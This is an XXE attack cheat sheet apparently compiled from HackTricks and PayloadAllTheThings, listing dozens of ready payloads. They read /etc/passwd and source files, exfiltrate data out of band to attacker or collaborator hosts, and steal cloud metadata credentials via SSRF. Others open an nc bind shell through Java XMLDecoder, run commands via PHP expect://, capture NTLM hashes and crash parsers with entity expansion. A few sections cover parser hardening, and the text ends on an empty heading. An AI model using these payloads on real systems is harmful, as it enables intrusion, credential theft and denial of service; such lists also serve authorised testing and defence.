# XXE — Tips

74 tips, payloads and methodology notes.

## PDF Upload: XXE and Same-Origin Policy Bypass

PDF files can contain actions, forms, and references to external resources, so an upload feature may expose more than document-rendering risk. The linked research documents historical Adobe Reader issues involving external entities and a same-origin-policy bypass, often described as a **CORS bypass**. Treat its proof of concept as version-specific: reproduce it only with the affected reader and browser integration, and verify current behavior independently.

> Source: HackTricks

---

## **SOAP - XEE**

```xml
<soap:Body><foo><![CDATA[<!DOCTYPE doc [<!ENTITY % dtd SYSTEM "http://x.x.x.x:22/"> %dtd;]><xxx/>]]></foo></soap:Body>
```

> Source: HackTricks

---

## Content-Type: From JSON to XEE

To change the request you could use a Burp Extension named “**Content Type Converter**“. [Here](https://exploitstube.com/xxe-for-fun-and-profit-converting-json-request-to-xml.html) you can find this example:

```xml
Content-Type: application/json;charset=UTF-8 {"root": {"root": { "firstName": "Avinash", "lastName": "", "country": "United States", "city": "ddd", "postalCode": "ddd" }}}
```

```xml
Content-Type: application/xml;charset=UTF-8 <?xml version="1.0" encoding="UTF-8" standalone="no"?> <!DOCTYPE testingxxe [<!ENTITY xxe SYSTEM "http://34.229.92.127:8000/TEST.ext" >]> <root> <root> <firstName>&xxe;</firstName> <lastName/> <country>United States</country> <city>ddd</city> <postalCode>ddd</postalCode> </root> </root>
```

Another example can be found [here](https://medium.com/hmif-itb/googlectf-2019-web-bnv-writeup-nicholas-rianto-putra-medium-b8e2d86d78b2).

> Source: HackTricks

---

## Content-Type: From x-www-urlencoded to XML

If a POST request accepts the data in XML format, you could try to exploit a XXE in that request. For example, if a normal request contains the following:

```xml
POST /action HTTP/1.0 Content-Type: application/x-www-form-urlencoded Content-Length: 7 foo=bar
```

Then you might be able submit the following request, with the same result:

```xml
POST /action HTTP/1.0 Content-Type: text/xml Content-Length: 52 <?xml version="1.0" encoding="UTF-8"?><foo>bar</foo>
```

> Source: HackTricks

---

## SVG - File Upload

Files uploaded by users to certain applications, which are then processed on the server, can exploit vulnerabilities in how XML or XML-containing file formats are handled. Common file formats like office documents (DOCX) and images (SVG) are based on XML. When users **upload images**, these images are processed or validated server-side. Even for applications expecting formats such as PNG or JPEG, the **server's image processing library might also support SVG images**. SVG, being an XML-based format, can be exploited by attackers to submit malicious SVG images, thereby exposing the server to XXE (XML External Entity) vulnerabilities. An example of such an exploit is shown below, where a malicious SVG image attempts to read system files: ```xml <svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="300" version="1.1" height="200"><image xlink:href="file:///etc/hostname"></image></svg> ``` Another method involves attempting to **execute commands** through the PHP "expect" wrapper: ```xml <svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="300" version="1.1" height="200"> <image xlink:href="expect://ls"></image> …
```

> Source: HackTricks

---

## Java XMLDecoder XEE to RCE

XMLDecoder is a Java class that creates objects based on a XML message. If a malicious user can get an application to use arbitrary data in a call to the method **readObject**, he will instantly gain code execution on the server.

> Source: HackTricks

---

## ProcessBuilder

```xml
<?xml version="1.0" encoding="UTF-8"?> <java version="1.7.0_21" class="java.beans.XMLDecoder"> <void class="java.lang.ProcessBuilder"> <array class="java.lang.String" length="6"> <void index="0"> <string>/usr/bin/nc</string> </void> <void index="1"> <string>-l</string> </void> <void index="2"> <string>-p</string> </void> <void index="3"> <string>9999</string> </void> <void index="4"> <string>-e</string> </void> <void index="5"> <string>/bin/sh</string> </void> </array> <void method="start" id="process"> </void> </void> </java>
```

> Source: HackTricks

---

## Using Runtime().exec()

```xml
<?xml version="1.0" encoding="UTF-8"?> <java version="1.7.0_21" class="java.beans.XMLDecoder"> <object class="java.lang.Runtime" method="getRuntime"> <void method="exec"> <array class="java.lang.String" length="6"> <void index="0"> <string>/usr/bin/nc</string> </void> <void index="1"> <string>-l</string> </void> <void index="2"> <string>-p</string> </void> <void index="3"> <string>9999</string> </void> <void index="4"> <string>-e</string> </void> <void index="5"> <string>/bin/sh</string> </void> </array> </void> </object> </java>
```

> Source: HackTricks

---

## **Error Based (system DTD)**

So what about blind XXE vulnerabilities when **out-of-band interactions are blocked** (external connections aren't available)? A loophole in the XML language specification can **expose sensitive data through error messages when a document's DTD blends internal and external declarations**. This issue allows for the internal redefinition of entities declared externally, facilitating the execution of error-based XXE attacks. Such attacks exploit the redefinition of an XML parameter entity, originally declared in an external DTD, from within an internal DTD. When out-of-band connections are blocked by the server, attackers must rely on local DTD files to conduct the attack, aiming to induce a parsing error to reveal sensitive information. Consider a scenario where the server's filesystem contains a DTD file at `/usr/local/app/schema.dtd`, defining an entity named `custom_entity`. An attacker can induce an XML parsing error revealing the contents of the `/etc/passwd` file by submitting a hybrid DTD as follows: ```xml <!DOCTYPE foo [ <!ENTITY % local_dtd SYSTEM "file:///usr/local/app/schema.dtd"> <!ENTITY % custom_entity ' <!ENTITY % file SYSTEM "file:///etc/passwd"> <!ENTITY % eval …
```

> Source: HackTricks

---

## Blind SSRF

Using the **previously commented technique** you can make the server access a server you control to show it's vulnerable. But, if that's not working, maybe is because **XML entities aren't allowed**, in that case you could try using **XML parameter entities**:

```xml
<?xml version="1.0" encoding="UTF-8"?> <!DOCTYPE test [ <!ENTITY % xxe SYSTEM "http://gtd8nhwxylcik0mt2dgvpeapkgq7ew.burpcollaborator.net"> %xxe; ]> <stockCheck><productId>3;</productId><storeId>1</storeId></stockCheck>
```

> Source: HackTricks

---

## Directory listing

In **Java** based applications it might be possible to **list the contents of a directory** via XXE with a payload like (just asking for the directory instead of the file):

```xml
<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE aa[<!ELEMENT bb ANY><!ENTITY xxe SYSTEM "file:///"><root><foo>&xxe;</foo></root> <?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root[<!ENTITY xxe SYSTEM "file:///etc/" >]><root><foo>&xxe;</foo></root>
```

> Source: HackTricks

---

## Billion Laugh Attack

```xml
<!DOCTYPE data [ <!ENTITY a0 "dos" > <!ENTITY a1 "&a0;&a0;&a0;&a0;&a0;&a0;&a0;&a0;&a0;&a0;"> <!ENTITY a2 "&a1;&a1;&a1;&a1;&a1;&a1;&a1;&a1;&a1;&a1;"> <!ENTITY a3 "&a2;&a2;&a2;&a2;&a2;&a2;&a2;&a2;&a2;&a2;"> <!ENTITY a4 "&a3;&a3;&a3;&a3;&a3;&a3;&a3;&a3;&a3;&a3;"> ]> <data>&a4;</data>
```

> Source: HackTricks

---

## Getting NTML

On Windows hosts it is possible to get the NTML hash of the web server user by setting a responder.py handler:

```bash
Responder.py -I eth0 -v
```

and by sending the following request

```xml
<!DOCTYPE foo [<!ENTITY example SYSTEM 'file://///attackerIp//randomDir/random.jpg'> ]> <data>&example;</data>
```

Then you can try to crack the hash using hashcat

> Source: HackTricks

---

## Error Based(External DTD)

… to load a nonexistent file, producing an error message that includes the contents of the `/etc/passwd` file as part of the file name. The malicious external DTD can be invoked with the following XML:

```xml
<?xml version="1.0" encoding="UTF-8"?> <!DOCTYPE stockCheck [<!ENTITY % error_dtd SYSTEM "http://web-attacker.com/error.dtd"> %error_dtd;]> <stockCheck><productId>3;</productId><storeId>1</storeId></stockCheck>
```

Upon execution, the web server's response should include an error message displaying the contents of the `/etc/passwd` file. .png>) _**Please notice that external DTD allows us to include one entity inside the second `eval`), but it is prohibited in the internal DTD. Therefore, you can't force an error without using an external DTD (usually).**_

> Source: HackTricks

---

## Finding DTDs inside the system

In the following awesome github repo you can find **paths of DTDs that can be present in the system**: Moreover, if you have the **Docker image of the victim system**, you can use the tool of the same repo to **scan** the **image** and **find** the path of **DTDs** present inside the system. Read the [Readme of the github](https://github.com/GoSecure/dtd-finder) to learn how.

```bash
java -jar dtd-finder-1.2-SNAPSHOT-all.jar /tmp/dadocker.tar Scanning TAR file /tmp/dadocker.tar [=] Found a DTD: /tomcat/lib/jsp-api.jar!/jakarta/servlet/jsp/resources/jspxml.dtd Testing 0 entities : [] [=] Found a DTD: /tomcat/lib/servlet-api.jar!/jakarta/servlet/resources/XMLSchema.dtd Testing 0 entities : []
```

> Source: HackTricks

---

## New Entity test

In this attack I'm going to test if a simple new ENTITY declaration is working

```xml
<?xml version="1.0" encoding="UTF-8"?> <!DOCTYPE foo [<!ENTITY toreplace "3"> ]> <stockCheck> <productId>&toreplace;</productId> <storeId>1</storeId> </stockCheck>
```

.png>)

> Source: HackTricks

---

## SSRF

An XXE could be used to abuse a SSRF inside a cloud

```xml
<?xml version="1.0" encoding="UTF-8"?> <!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/admin"> ]> <stockCheck><productId>&xxe;</productId><storeId>1</storeId></stockCheck>
```

> Source: HackTricks

---

## XXE via Office Open XML Parsers

Office Open XML formats are ZIP archives containing XML parts. A real PhpSpreadsheet advisory demonstrates that placing an external-entity declaration in an XLSX part such as `xl/sharedStrings.xml` can trigger XXE when the server extracts and parses the workbook. A dedicated OOXML lab provides additional attack context and worked DOCX/XLSX examples. The ability to **upload Microsoft Office documents is offered by many web applications**, which then proceed to extract certain details from these documents. For instance, a web application may allow users to import data by uploading an XLSX format spreadsheet. In order for the parser to extract the data from the spreadsheet, it will inevitably need to parse at least one XML file. To test for this vulnerability, it is necessary to create a **Microsoft Office file containing an XXE payload**. The first step is to create an empty directory to which the document can be unzipped. Once the document has been unzipped, the XML file located at `./unzipped/word/document.xml` should be opened and edited in a preferred text editor (such as vim). The XML should be modified to include the desired XXE payload, often starting with an HTTP request. …

> Source: HackTricks

---

## Base64

**Extract** _**index.php**_

```xml
<!DOCTYPE replace [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=index.php"> ]>
```

> Source: HackTricks

---

## **Extract external resource**

```xml
<!DOCTYPE replace [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=http://10.0.0.3"> ]>
```

> Source: HackTricks

---

## Remote code execution

**If PHP "expect" module is loaded**

```xml
<?xml version="1.0" encoding="ISO-8859-1"?> <!DOCTYPE foo [ <!ELEMENT foo ANY > <!ENTITY xxe SYSTEM "expect://id" >]> <creds> <user>&xxe;</user> <pass>mypass</pass> </creds>
```

> Source: HackTricks

---

## Ping back

Simple HTTP request to attackers server

```xml
<?xml version="1.0" encoding="UTF-8"?> <!DOCTYPE title [ <!ELEMENT title ANY > <!ENTITY xxe SYSTEM "http://<AttackIP>/rssXXE" >]> <rss version="2.0" xmlns:atom="http://www.w3.org/2005/Atom"> <channel> <title>XXE Test Blog</title> <link>http://example.com/</link> <description>XXE Test Blog</description> <lastBuildDate>Mon, 02 Feb 2015 00:00:00 -0000</lastBuildDate> <item> <title>&xxe;</title> <link>http://example.com</link> <description>Test Post</description> <author>author@example.com</author> <pubDate>Mon, 02 Feb 2015 00:00:00 -0000</pubDate> </item> </channel> </rss>
```

> Source: HackTricks

---

## Read file

```xml
<?xml version="1.0" encoding="UTF-8"?> <!DOCTYPE title [ <!ELEMENT title ANY > <!ENTITY xxe SYSTEM "file:///etc/passwd" >]> <rss version="2.0" xmlns:atom="http://www.w3.org/2005/Atom"> <channel> <title>The Blog</title> <link>http://example.com/</link> <description>A blog about things</description> <lastBuildDate>Mon, 03 Feb 2014 00:00:00 -0000</lastBuildDate> <item> <title>&xxe;</title> <link>http://example.com</link> <description>a post</description> <author>author@example.com</author> <pubDate>Mon, 03 Feb 2014 00:00:00 -0000</pubDate> </item> </channel> </rss>
```

> Source: HackTricks

---

## Read source code

Using PHP base64 filter

```xml
<?xml version="1.0" encoding="UTF-8"?> <!DOCTYPE title [ <!ELEMENT title ANY > <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=file:///challenge/web-serveur/ch29/index.php" >]> <rss version="2.0" xmlns:atom="http://www.w3.org/2005/Atom"> <channel> <title>The Blog</title> <link>http://example.com/</link> <description>A blog about things</description> <lastBuildDate>Mon, 03 Feb 2014 00:00:00 -0000</lastBuildDate> <item> <title>&xxe;</title> <link>http://example.com</link> <description>a post</description> <author>author@example.com</author> <pubDate>Mon, 03 Feb 2014 00:00:00 -0000</pubDate> </item> </channel> </rss>
```

> Source: HackTricks

---

## Java DocumentBuilderFactory hardening example

Java applications frequently parse XML using `DocumentBuilderFactory`. By default the factory **allows external entity resolution**, making it vulnerable to XXE and SSRF if no additional hardening flags are set:

```java
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance(); DocumentBuilder builder = dbf.newDocumentBuilder(); // XXE-prone
```

Secure configuration example:

```java
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance(); // Completely forbid any DOCTYPE declarations (best-effort defence) dbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true); // Disable expansion of external entities dbf.setFeature("http://xml.org/sax/features/external-general-entities", false); dbf.setFeature("http://xml.org/sax/features/external-parameter-entities", false); // Enable "secure processing" which applies additional limits dbf.setFeature(javax.xml.XMLConstants.FEATURE_SECURE_PROCESSING, true); // Defensive extras dbf.setXIncludeAware(false); dbf.setExpandEntityReferences(false); DocumentBuilder builder = dbf.newDocumentBuilder();
```

If the application must support DTDs internally, keep `disallow-doctype-decl` disabled but **always** leave the …

> Source: HackTricks

---

## Python lxml Parameter-Entity XXE (Error-Based File Disclosure)

> [!INFO] > The Python library **lxml** uses **libxml2** under the hood. Versions prior to **lxml 5.4.0 / libxml2 2.13.8** still expand *parameter* entities even when `resolve_entities=False`, making them reachable when the application enables `load_dtd=True` and/or `resolve_entities=True`. This allows Error-Based XXE payloads that embed the contents of local files into the parser error message.

> Source: HackTricks

---

## Key takeaways

* **Parameter entities** are still expanded by libxml2 even when `resolve_entities` should block XXE. * An **invalid URI** or **non-existent file** is enough to concatenate controlled data into the thrown exception. * The technique works **without outbound connectivity**, making it ideal for strictly egress-filtered environments.

> Source: HackTricks

---

## Mitigation guidance

* Upgrade to **lxml ≥ 5.4.0** and ensure the underlying **libxml2** is **≥ 2.13.8**. * Disable `load_dtd` and/or `resolve_entities` unless absolutely required. * Avoid returning raw parser errors to the client.

> Source: HackTricks

---

## XXE in JMF/Print Orchestration Services → SSRF

Some print workflow/orchestration platforms expose a network-facing Job Messaging Format (JMF) listener that accepts XML over TCP. If the underlying parser accepts a `DOCTYPE` and resolves external entities, you can leverage a classical XXE to force the server to make outbound requests (SSRF) or access local resources. Key points observed in the wild: - Network listener (e.g., JMF client) on a dedicated port (commonly 4004 in Xerox FreeFlow Core). - Java-based XML parsing inside a jar (e.g., `jmfclient.jar`) without `disallow-doctype-decl` or entity resolution disabled. - Out-of-band callbacks reliably confirm exploitation. Minimal JMF-style SSRF probe (structure varies by product but the DOCTYPE is what matters):

```xml
<?xml version="1.0" encoding="UTF-8"?> <!DOCTYPE JMF [ <!ENTITY probe SYSTEM "http://attacker-collab.example/oob"> ]> <JMF SenderID="hacktricks" Version="1.3" TimeStamp="2025-08-13T10:10:10Z"> <Query Type="KnownMessages">&probe;</Query> </JMF>
```

Notes: - Replace the entity URL with your collaborator. If SSRF is possible the server will resolve it while parsing the message. - Hardenings to look for: `disallow-doctype-decl=true`, `external-general-entities=false`, …

> Source: HackTricks

---

## Base64

```xml
<!DOCTYPE test [ <!ENTITY % init SYSTEM "data://text/plain;base64,ZmlsZTovLy9ldGMvcGFzc3dk"> %init; ]><foo/>
```

This only work if the XML server accepts the `data://` protocol.

> Source: HackTricks

---

## File:/ Protocol Bypass

If the web is using PHP, instead of using `file:/` you can use **php wrappers**`php://filter/convert.base64-encode/resource=` to **access internal files**. If the web is using Java you may check the [**jar: protocol**](xxe-xee-xml-external-entity.md#jar-protocol).

> Source: HackTricks

---

## HTML Entities

Trick from [**https://github.com/Ambrotd/XXE-Notes**](https://github.com/Ambrotd/XXE-Notes)\ You can create an **entity inside an entity** encoding it with **html entities** and then call it to **load a dtd**.\ Note that the **HTML Entities** used needs to be **numeric** (like \[in this example]\([https://gchq.github.io/CyberChef/index.html#recipe=To_HTML_Entity%28true,'Numeric entities'%29\&input=PCFFTlRJVFkgJSBkdGQgU1lTVEVNICJodHRwOi8vMTcyLjE3LjAuMTo3ODc4L2J5cGFzczIuZHRkIiA%2B)\\](<https://gchq.github.io/CyberChef/index.html#recipe=To_HTML_Entity%28true,%27Numeric%20entities%27%29&input=PCFFTlRJVFkgJSBkdGQgU1lTVEVNICJodHRwOi8vMTcyLjE3LjAuMTo3ODc4L2J5cGFzczIuZHRkIiA%2B)%5C>)). ```xml <?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY % a "<&#x21;&#x45;&#x4E;&#x54;&#x49;&#x54;&#x59;&#x25;&#x64;&#x74;&#x64;&#x53;&#x59;&#x53;&#x54;&#x45;&#x4D;&#x22;&#x68;&#x74;&#x74;&#x70;&#x3A;&#x2F;&#x2F;&#x6F;&#x75;&#x72;&#x73;&#x65;&#x72;&#x76;&#x65;&#x72;&#x2E;&#x63;&#x6F;&#x6D;&#x2F;&#x62;&#x79;&#x70;&#x61;&#x73;&#x73;&#x2E;&#x64;&#x74;&#x64;&#x22;&#x3E;" >%a;%dtd;]> <data> <env>&exfil;</env> </data> ``` DTD example: ```xml <!ENTITY % data SYSTEM …
```

> Source: HackTricks

---

## UTF-7

You can use the \[**"Encode Recipe**" of cyberchef here ]\(\[[https://gchq.github.io/CyberChef/index.html#recipe=Encode_text%28'UTF-7](https://gchq.github.io/CyberChef/#recipe=Encode_text%28'UTF-7) %2865000%29'%29\&input=PCFET0NUWVBFIGZvbyBbPCFFTlRJVFkgZXhhbXBsZSBTWVNURU0gIi9ldGMvcGFzc3dkIj4gXT4KPHN0b2NrQ2hlY2s%2BPHByb2R1Y3RJZD4mZXhhbXBsZTs8L3Byb2R1Y3RJZD48c3RvcmVJZD4xPC9zdG9yZUlkPjwvc3RvY2tDaGVjaz4)to]\([https://gchq.github.io/CyberChef/index.html#recipe=Encode_text%28'UTF-7 %2865000%29'%29\&input=PCFET0NUWVBFIGZvbyBbPCFFTlRJVFkgZXhhbXBsZSBTWVNURU0gIi9ldGMvcGFzc3dkIj4gXT4KPHN0b2NrQ2hlY2s%2BPHByb2R1Y3RJZD4mZXhhbXBsZTs8L3Byb2R1Y3RJZD48c3RvcmVJZD4xPC9zdG9yZUlkPjwvc3RvY2tDaGVjaz4%29to](https://gchq.github.io/CyberChef/#recipe=Encode_text%28%27UTF-7%20%2865000%29%27%29&input=PCFET0NUWVBFIGZvbyBbPCFFTlRJVFkgZXhhbXBsZSBTWVNURU0gIi9ldGMvcGFzc3dkIj4gXT4KPHN0b2NrQ2hlY2s%2BPHByb2R1Y3RJZD4mZXhhbXBsZTs8L3Byb2R1Y3RJZD48c3RvcmVJZD4xPC9zdG9yZUlkPjwvc3RvY2tDaGVjaz4%29to)) transform to UTF-7. ```xml <!xml version="1.0" encoding="UTF-7"?--> …
```

> Source: HackTricks

---

## XLIFF - XXE

This example is inspired in [https://pwn.vg/articles/2021-06/local-file-read-via-error-based-xxe](https://pwn.vg/articles/2021-06/local-file-read-via-error-based-xxe) XLIFF (XML Localization Interchange File Format) is utilized to standardize data exchange in localization processes. It's an XML-based format primarily used for transferring localizable data among tools during localization and as a common exchange format for CAT (Computer-Aided Translation) tools.

> Source: HackTricks

---

## Blind Request Analysis

A request is made to the server with the following content: ```xml ------WebKitFormBoundaryqBdAsEtYaBjTArl3 Content-Disposition: form-data; name="file"; filename="xxe.xliff" Content-Type: application/x-xliff+xml <?xml version="1.0" encoding="UTF-8"?> <!DOCTYPE XXE [ <!ENTITY % remote SYSTEM "http://redacted.burpcollaborator.net/?xxe_test"> %remote; ]> <xliff srcLang="en" trgLang="ms-MY" version="2.0"></xliff> ------WebKitFormBoundaryqBdAsEtYaBjTArl3-- ``` However, this request triggers an internal server error, specifically mentioning a problem with the markup declarations: ```json { "status": 500, "error": "Internal Server Error", "message": "Error systemId: http://redacted.burpcollaborator.net/?xxe_test; The markup declarations contained or pointed to by the document type declaration must be well-formed." } ``` Despite the error, a hit is recorded on Burp Collaborator, indicating some level of interaction with the external entity. Out of Band Data Exfiltration To exfiltrate data, a modified request is sent: ``` ------WebKitFormBoundaryqBdAsEtYaBjTArl3 Content-Disposition: form-data; name="file"; filename="xxe.xliff" Content-Type: application/x-xliff+xml <?xml version="1.0" …
```

> Source: HackTricks

---

## XML Basics

XML is a markup language designed for data storage and transport, featuring a flexible structure that allows for the use of descriptively named tags. It differs from HTML by not being limited to a set of predefined tags. XML's significance has declined with the rise of JSON, despite its initial role in AJAX technology. - **Data Representation through Entities**: Entities in XML enable the representation of data, including special characters like `&lt;` and `&gt;`, which correspond to `<` and `>` to avoid conflict with XML's tag system. - **Defining XML Elements**: XML allows for the definition of element types, outlining how elements should be structured and what content they may contain, ranging from any type of content to specific child elements. - **Document Type Definition (DTD)**: DTDs are crucial in XML for defining the document's structure and the types of data it can contain. They can be internal, external, or a combination, guiding how documents are formatted and validated. - **Custom and External Entities**: XML supports the creation of custom entities within a DTD for flexible data representation. External entities, defined with a URL, raise security concerns, …

> Source: HackTricks

---

## Xxe

POST /carbon/generic/save_artifact_ajaxprocessor.jsp HTTP/1.1 Host: [redacted] Content-Type: application/x-www-form-urlencoded Content-Length: 141 payload=<%3fxml+version%3d"1.0"+%3f><!DOCTYPE+a+[+<!ENTITY+%25+xxe+SYSTEM+"http%3a//addreittnltigjn13qpf58vk4ba2ytmi.oastify.com">%25xxe%3b>]> >> then check collaborator for http Tips: -- try change content type to text/xml or application/x-www-form-urlencoded Payloads: <foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="http://burpcollaborator/foo"/></foo> <!DOCTYPE a PUBLIC "-//B/A/EN" "HELLO_XXE"><a></a> <?xml version="1.0" ?><!DOCTYPE a [ <!ENTITY % xxe SYSTEM "http://burpcollaborator">%xxe;>]> XXE via SVG File Upload: <?xml version="1.0" standalone="yes"?> <!DOCTYPE test [ <!ENTITY xxe SYSTEM "file:///etc/hostname" > ]> <svg width="128px" height="128px" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" version="1.1"> <text font-size="16" x="0" y="16">&xxe;</text></svg>

---

## XML External Entity

> An XML External Entity attack is a type of attack against an application that parses XML input and allows XML entities. XML entities can be used to tell the XML parser to fetch specific content on the server.

> Source: PayloadAllTheThings

---

## Detect The Vulnerability

**Internal Entity**: If an entity is declared within a DTD it is called an internal entity. Syntax: `<!ENTITY entity_name "entity_value">` **External Entity**: If an entity is declared outside a DTD it is called an external entity. Identified by `SYSTEM`. Syntax: `<!ENTITY entity_name SYSTEM "entity_value">` Basic entity test, when the XML parser parses the external entities the result should contain "John" in `firstName` and "Doe" in `lastName`. Entities are defined inside the `DOCTYPE` element.

```xml
<!DOCTYPE replace [<!ENTITY example "Doe"> ]> <userInfo> <firstName>John</firstName> <lastName>&example;</lastName> </userInfo>
```

It might help to set the `Content-Type: application/xml` in the request when sending XML payload to the server. These are different types of entities in XML: | Type | Prefix | Where usable | | ---------------- | -------- | --------------------------- | | General entity | `&name;` | Inside XML document content | | Parameter entity | `%name;` | Only inside the DTD |

> Source: PayloadAllTheThings

---

## Exploiting Blind XXE to Exfiltrate Data Out of Band

Sometimes you won't have a result outputted in the page but you can still extract the data with an out of band attack.

> Source: PayloadAllTheThings

---

## Basic Blind XXE

The easiest way to test for a blind XXE is to try to load a remote resource such as a callback endpoint controlled by the tester.

```xml
<?xml version="1.0" ?> <!DOCTYPE root [ <!ENTITY % ext SYSTEM "http://[ATTACKER.DOMAIN.TLD]/x"> %ext; ]> <r></r>
```

```xml
<!DOCTYPE root [<!ENTITY test SYSTEM 'http://[ATTACKER.DOMAIN.TLD]'>]> <root>&test;</root>
```

Send the content of `/etc/passwd` to `http://[ATTACKER.DOMAIN.TLD]`, you may receive only the first line.

```xml
<?xml version="1.0" encoding="ISO-8859-1"?> <!DOCTYPE foo [ <!ELEMENT foo ANY > <!ENTITY % xxe SYSTEM "file:///etc/passwd" > <!ENTITY callhome SYSTEM "http://[ATTACKER.DOMAIN.TLD]/?%xxe;"> ] > <foo>&callhome;</foo>
```

> Source: PayloadAllTheThings

---

## Error Based - Using Local DTD File

If error based exfiltration is possible, you can still rely on a local DTD to do concatenation tricks. Payload to confirm that error message include filename.

```xml
<!DOCTYPE root [ <!ENTITY % local_dtd SYSTEM "file:///abcxyz/"> %local_dtd; ]> <root></root>
```

- [GoSecure/dtd-finder](https://github.com/GoSecure/dtd-finder/blob/master/list/xxe_payloads.md) - List DTDs and generate XXE payloads using those local DTDs.

> Source: PayloadAllTheThings

---

## Linux Local DTD

Short list of DTD files already stored on Linux systems; list them with `locate .dtd`:

```xml
/usr/share/xml/fontconfig/fonts.dtd /usr/share/xml/scrollkeeper/dtds/scrollkeeper-omf.dtd /usr/share/xml/svg/svg10.dtd /usr/share/xml/svg/svg11.dtd /usr/share/yelp/dtd/docbookx.dtd
```

The file `/usr/share/xml/fontconfig/fonts.dtd` has an injectable entity `%constant` at line 148: `<!ENTITY % constant 'int|double|string|matrix|bool|charset|langset|const'>` The final payload becomes:

```xml
<!DOCTYPE message [ <!ENTITY % local_dtd SYSTEM "file:///usr/share/xml/fontconfig/fonts.dtd"> <!ENTITY % constant 'aaa)> <!ENTITY &#x25; file SYSTEM "file:///etc/passwd"> <!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///patt/&#x25;file;&#x27;>"> &#x25;eval; &#x25;error; <!ELEMENT aa (bb'> %local_dtd; ]> <message>Text</message>
```

> Source: PayloadAllTheThings

---

## Windows Local DTD

Payloads from [infosec-au/xxe-windows.md](https://gist.github.com/infosec-au/2c60dc493053ead1af42de1ca3bdcc79). - Disclose local file

```xml
<!DOCTYPE doc [ <!ENTITY % local_dtd SYSTEM "file:///C:\Windows\System32\wbem\xml\cim20.dtd"> <!ENTITY % SuperClass '> <!ENTITY &#x25; file SYSTEM "file://D:\webserv2\services\web.config"> <!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file://t/#&#x25;file;&#x27;>"> &#x25;eval; &#x25;error; <!ENTITY test "test"' > %local_dtd; ]><xxx>anything</xxx>
```

- Disclose HTTP Response

```xml
<!DOCTYPE doc [ <!ENTITY % local_dtd SYSTEM "file:///C:\Windows\System32\wbem\xml\cim20.dtd"> <!ENTITY % SuperClass '> <!ENTITY &#x25; file SYSTEM "https://erp.company.com"> <!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file://test/#&#x25;file;&#x27;>"> &#x25;eval; &#x25;error; <!ENTITY test "test"' > %local_dtd; ]><xxx>anything</xxx>
```

> Source: PayloadAllTheThings

---

## Exploiting XXE to Perform a Denial of Service

… :warning: : These attacks might kill the service or the server, do not use them on the production.

> Source: PayloadAllTheThings

---

## Parameters Laugh Attack

A variant of the Billion Laughs attack, using delayed interpretation of parameter entities, by Sebastian Pipping.

```xml
<!DOCTYPE r [ <!ENTITY % pe_1 ""> <!ENTITY % pe_2 "&#37;pe_1;&#37;pe_1;"> <!ENTITY % pe_3 "&#37;pe_2;&#37;pe_2;"> <!ENTITY % pe_4 "&#37;pe_3;&#37;pe_3;"> %pe_4; ]> <r/>
```

> Source: PayloadAllTheThings

---

## Classic XXE

We try to display the content of the file `/etc/passwd`.

```xml
<?xml version="1.0"?><!DOCTYPE root [<!ENTITY test SYSTEM 'file:///etc/passwd'>]><root>&test;</root>
```

```xml
<?xml version="1.0"?> <!DOCTYPE data [ <!ELEMENT data (#ANY)> <!ENTITY file SYSTEM "file:///etc/passwd"> ]> <data>&file;</data>
```

```xml
<?xml version="1.0" encoding="ISO-8859-1"?> <!DOCTYPE foo [ <!ELEMENT foo ANY > <!ENTITY xxe SYSTEM "file:///etc/passwd" >]><foo>&xxe;</foo>
```

```xml
<?xml version="1.0" encoding="ISO-8859-1"?> <!DOCTYPE foo [ <!ELEMENT foo ANY > <!ENTITY xxe SYSTEM "file:///c:/boot.ini" >]><foo>&xxe;</foo>
```

:warning: `SYSTEM` and `PUBLIC` are almost synonym.

```ps1
<!ENTITY % xxe PUBLIC "Random Text" "URL"> <!ENTITY xxe PUBLIC "Any TEXT" "URL">
```

> Source: PayloadAllTheThings

---

## Classic XXE Base64 Encoded

```xml
<!DOCTYPE test [ <!ENTITY % init SYSTEM "data://text/plain;base64,ZmlsZTovLy9ldGMvcGFzc3dk"> %init; ]><foo/>
```

> Source: PayloadAllTheThings

---

## PHP Wrapper Inside XXE

```xml
<!DOCTYPE replace [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=index.php"> ]> <contacts> <contact> <name>Jean &xxe; Dupont</name> <phone>00 11 22 33 44</phone> <address>42 rue du CTF</address> <zipcode>75000</zipcode> <city>Paris</city> </contact> </contacts>
```

```xml
<?xml version="1.0" encoding="ISO-8859-1"?> <!DOCTYPE foo [ <!ELEMENT foo ANY > <!ENTITY % xxe SYSTEM "php://filter/convert.base64-encode/resource=http://10.0.0.3" > ]> <foo>&xxe;</foo>
```

> Source: PayloadAllTheThings

---

## XInclude Attacks

When you can't modify the **DOCTYPE** element use the **XInclude** to target

```xml
<foo xmlns:xi="http://www.w3.org/2001/XInclude"> <xi:include parse="text" href="file:///etc/passwd"/></foo>
```

> Source: PayloadAllTheThings

---

## Bypass via Character Encoding

